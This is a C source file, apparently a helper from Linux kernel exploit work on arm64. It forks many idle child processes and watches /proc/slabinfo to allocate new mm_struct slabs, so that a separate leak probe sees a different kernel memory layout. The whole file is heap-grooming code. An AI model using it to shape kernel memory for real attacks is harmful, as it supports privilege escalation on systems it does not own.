/* Determine empirically whether consuming several mm_struct slabs in a row
 * eventually produces a lower-half (bit15 == 0) slab base.
 *
 * The base is not directly observable from user space, but the slab count is,
 * and the mm_struct of a freshly forked child can be located through
 * kpageflags... except KPF_SLAB is broken here.  So instead: fork N children,
 * read /proc/slabinfo to see how many new slabs appeared, and dump each child's
 * kernel stack pointer via /proc/<pid>/stat's kstkesp field -- which on arm64
 * is 0.  Not usable either.
 *
 * Practical approach: rely on the probe's own leak to report the base, and use
 * this tool only to consume slabs so the next leak has a different layout.
 */
#define _GNU_SOURCE
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static long cache_slabs(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    if (!f) return -1;
    char line[1024], n[64];
    long a, t, r = -1;
    while (fgets(line, sizeof line, f))
        if (sscanf(line, "%63s %ld %ld", n, &a, &t) == 3 && !strcmp(n, name)) { r = t; break; }
    fclose(f);
    return r;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int want = argc > 1 ? atoi(argv[1]) : 4;
    long before = cache_slabs("mm_struct");
    printf("[ap] want %d new slabs, start=%ld\n", want, before);

    pid_t *kids = calloc(8192, sizeof(*kids));
    int n = 0, made = 0;
    long prev = before;
    while (n < 8000 && made < want) {
        pid_t p = fork();
        if (p < 0) break;
        if (p == 0) { for (;;) pause(); }
        kids[n++] = p;
        long cur = cache_slabs("mm_struct");
        if (cur > prev) { made++; prev = cur; }
    }
    printf("[ap] opened %d new slabs with %d children (slabs=%ld)\n",
           made, n, cache_slabs("mm_struct"));

    /* Keep them alive so the caller can inspect; they die with this process. */
    printf("[ap] holding 60s\n");
    sleep(60);
    for (int i = 0; i < n; i++) kill(kids[i], SIGKILL);
    for (int i = 0; i < n; i++) waitpid(kids[i], NULL, 0);
    return 0;
}
